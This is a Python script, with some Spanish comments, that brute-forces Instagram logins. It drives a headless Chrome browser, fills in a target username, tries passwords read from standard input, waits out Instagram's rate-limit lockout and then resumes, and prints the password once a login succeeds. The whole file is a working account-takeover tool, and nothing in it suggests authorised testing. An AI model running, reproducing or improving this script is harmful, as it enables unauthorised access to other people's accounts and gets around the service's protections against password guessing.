#!/bin/python
from splinter import Browser
import time
import sys

wait_time = (11 * 60 + 35)  # 11 mins and 35 seconds
problem_logging_in = "There was a problem logging you into Instagram. Please try again soon."

def logInSuccess(browser):
    user_err_msg = "The username you entered doesn't belong to an account. Please check your username and try again."
    pass_err_msg = "Sorry, your password was incorrect. Please double-check your password."
    return not(browser.is_text_present(user_err_msg) or browser.is_text_present(pass_err_msg))

correctPassword = None
account_username = sys.argv[1]

with Browser('chrome', headless=True) as browser:
    browser.visit('https://www.instagram.com')
    time.sleep(5)  # Esperar que cargue la página

    # Intentar cerrar pop-up de cookies o similares
    try:
        accept_button = browser.find_by_xpath('//button[contains(text(),"Accept")]')
        if accept_button:
            accept_button.first.click()
            time.sleep(2)
    except:
        pass

    # Forzar click al botón Log in
    login_button = browser.find_by_text('Log in').first
    browser.evaluate_script("arguments[0].click();", login_button._element)

    username_form = browser.find_by_name('username').first
    password_form = browser.find_by_name('password').first

    username_form.fill(account_username)

    for password in sys.stdin:
        password = password.strip()  # Limpiar saltos de línea y espacios
        if len(password) < 6:
            print('Skipping password: ' + password)
            continue

        print('Testing password: ' + password)
        password_form.clear()
        password_form.fill(password)

        # Forzar click en Log in para intentar el acceso
        login_button = browser.find_by_text('Log in').first
        browser.evaluate_script("arguments[0].click();", login_button._element)

        if browser.is_text_present(problem_logging_in):
            print('Waiting for timeout to end.')
            time.sleep(wait_time)
            print('Timeout has ended, resuming.')
        elif logInSuccess(browser):
            correctPassword = password
            break

    if correctPassword is None:
        print("Unable to find correct password.")
    else:
        print("Password for username: " + account_username + " = " + correctPassword)
